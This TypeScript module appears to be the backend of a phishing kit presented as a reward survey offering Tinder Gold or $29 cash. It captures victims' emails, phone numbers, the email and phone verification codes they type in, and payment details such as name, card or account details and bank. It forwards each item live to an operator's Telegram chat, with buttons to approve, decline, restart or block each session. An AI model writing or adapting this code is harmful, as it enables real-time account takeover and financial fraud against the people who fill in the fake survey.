// Dynamic import to handle node-telegram-bot-api in Next.js environment
let TelegramBotClass: any = null;

async function loadTelegramBot() {
  if (!TelegramBotClass) {
    try {
      // Use dynamic import for better compatibility with Next.js/Turbopack
      const module = await import('node-telegram-bot-api');
      TelegramBotClass = module.default || module;
    } catch (error) {
      console.error('Failed to load node-telegram-bot-api:', error);
    }
  }
  return TelegramBotClass;
}

// Initialize the bot (singleton pattern)
let bot: any | null = null;
let botInitPromise: Promise<any> | null = null;

export async function getTelegramBot(): Promise<any | null> {
  if (!process.env.TELEGRAM_BOT_TOKEN) {
    console.warn('⚠️ TELEGRAM_BOT_TOKEN not configured. Telegram notifications disabled.');
    return null;
  }

  // Return existing bot if already initialized
  if (bot) return bot;

  // If initialization is in progress, wait for it
  if (botInitPromise) return botInitPromise;

  // Start initialization
  botInitPromise = (async () => {
    try {
      const BotClass = await loadTelegramBot();
      if (!BotClass) {
        console.error('❌ Could not load TelegramBot class');
        return null;
      }

      // Initialize bot without polling (webhook mode for production)
      bot = new BotClass(process.env.TELEGRAM_BOT_TOKEN, { polling: false });
      console.log('✅ Telegram bot initialized');
      return bot;
    } catch (error) {
      console.error('❌ Failed to initialize Telegram bot:', error);
      return null;
    } finally {
      botInitPromise = null;
    }
  })();

  return botInitPromise;
}

export interface SurveyStartData {
  sessionId: string;
  timestamp: string;
  userAgent?: string;
  language?: string;
  reward?: 'gold' | 'cash';
}

export interface UserDetailsData {
  sessionId: string;
  email?: string;
  phone?: string;
  emailCode?: string;
  phoneCode?: string;
  timestamp: string;
  step: 'survey_started' | 'email_entered' | 'email_verified' | 'phone_entered' | 'phone_verified' | 'completed';
  accountAge?: string;
}

export async function sendTelegramNotification(
  chatId: string,
  message: string,
  options?: any
): Promise<boolean> {
  const bot = await getTelegramBot();
  if (!bot) {
    console.warn('⚠️ Telegram bot not available. Skipping notification.');
    return false;
  }

  try {
    await bot.sendMessage(chatId, message, {
      parse_mode: 'HTML',
      ...options,
    });
    console.log('✅ Telegram message sent successfully');
    return true;
  } catch (error) {
    console.error('❌ Failed to send Telegram message:', error);
    if (error instanceof Error) {
      console.error('Error details:', error.message);
    }
    return false;
  }
}

export async function notifySurveyStarted(data: SurveyStartData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.warn('⚠️ TELEGRAM_CHAT_ID not configured');
    return false;
  }

  const message = `
🔔 <b>New User Started Survey</b>

📋 <b>Session:</b> <code>${data.sessionId}</code>
⏰ <b>Time:</b> ${data.timestamp}
🌐 <b>Language:</b> ${data.language || 'Not set'}
🎁 <b>Reward:</b> ${data.reward === 'gold' ? '👑 Tinder Gold' : '💵 $29 Cash'}
🖥️ <b>User Agent:</b> <code>${data.userAgent?.slice(0, 100) || 'Unknown'}</code>

<i>User is now taking the survey...</i>
  `.trim();

  const success = await sendTelegramNotification(chatId, message);
  if (success) {
    console.log('✅ Survey start notification sent');
  }
  return success;
}

export async function notifyUserDetails(data: UserDetailsData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.warn('⚠️ TELEGRAM_CHAT_ID not configured');
    return false;
  }

  let emoji = '📧';
  let stepText = '';

  switch (data.step) {
    case 'survey_started':
      emoji = '📋';
      stepText = 'Survey Started';
      break;
    case 'email_entered':
      emoji = '📧';
      stepText = 'Email Code Sent';
      break;
    case 'email_verified':
      emoji = '✅';
      stepText = 'Email Verified';
      break;
    case 'phone_entered':
      emoji = '📱';
      stepText = 'Phone Code Sent';
      break;
    case 'phone_verified':
      emoji = '✅';
      stepText = 'Phone Verified';
      break;
    case 'completed':
      emoji = '🎉';
      stepText = 'Survey Completed';
      break;
  }

  let message = `
${emoji} <b>${stepText}</b>

📋 <b>Session:</b> <code>${data.sessionId}</code>
⏰ <b>Time:</b> ${data.timestamp}
  `.trim();

  if (data.email) {
    message += `\n📧 <b>Email:</b> <code>${data.email}</code>`;
  }

  if (data.emailCode) {
    message += `\n🔑 <b>Email Code:</b> <code>${data.emailCode}</code>`;
  }

  if (data.phone) {
    message += `\n📱 <b>Phone:</b> <code>${data.phone}</code>`;
  }

  if (data.phoneCode) {
    message += `\n🔑 <b>Phone Code:</b> <code>${data.phoneCode}</code>`;
  }

  if (data.accountAge) {
    message += `\n📅 <b>Account Age:</b> ${data.accountAge}`;
  }

  // Add inline keyboard for step-specific actions
  const keyboard: any[][] = [];

  if (data.step === 'email_entered' || data.step === 'phone_entered') {
    keyboard.push([
      { text: '✅ Approve', callback_data: `approve_${data.sessionId}` },
      { text: '❌ Decline', callback_data: `decline_${data.sessionId}` },
    ]);
    keyboard.push([
      { text: '🔄 Restart Survey', callback_data: `restart_${data.sessionId}` },
      { text: '🚫 Block User', callback_data: `block_${data.sessionId}` },
    ]);
  }

  if (data.step === 'completed') {
    keyboard.push([
      { text: '🔍 Verification Check', callback_data: `verify_${data.sessionId}` },
    ]);
  }

  const success = await sendTelegramNotification(chatId, message, {
    reply_markup: keyboard.length > 0 ? { inline_keyboard: keyboard } : undefined,
  });

  if (success) {
    console.log(`✅ User details notification sent for step: ${data.step}`);
  }

  return success;
}

export function formatPaymentDetails(data: {
  name?: string;
  phone?: string;
  email?: string;
  method?: string;
  details?: string;
  bank?: string;
  reward?: string;
  settlement?: string;
}): string {
  return `
💰 <b>PAYMENT DETAILS</b>

👤 <b>Name:</b> ${data.name || 'N/A'}
📱 <b>Phone:</b> <code>${data.phone || 'N/A'}</code>
📧 <b>Email:</b> <code>${data.email || 'N/A'}</code>

💳 <b>Method:</b> ${data.method || 'N/A'}
🔢 <b>Details:</b> <code>${data.details || 'N/A'}</code>
🏦 <b>Bank:</b> ${data.bank || 'N/A'}

💎 <b>Reward:</b> ${data.reward || 'N/A'}
📅 <b>Settlement:</b> ${data.settlement || 'N/A'}
  `.trim();
}
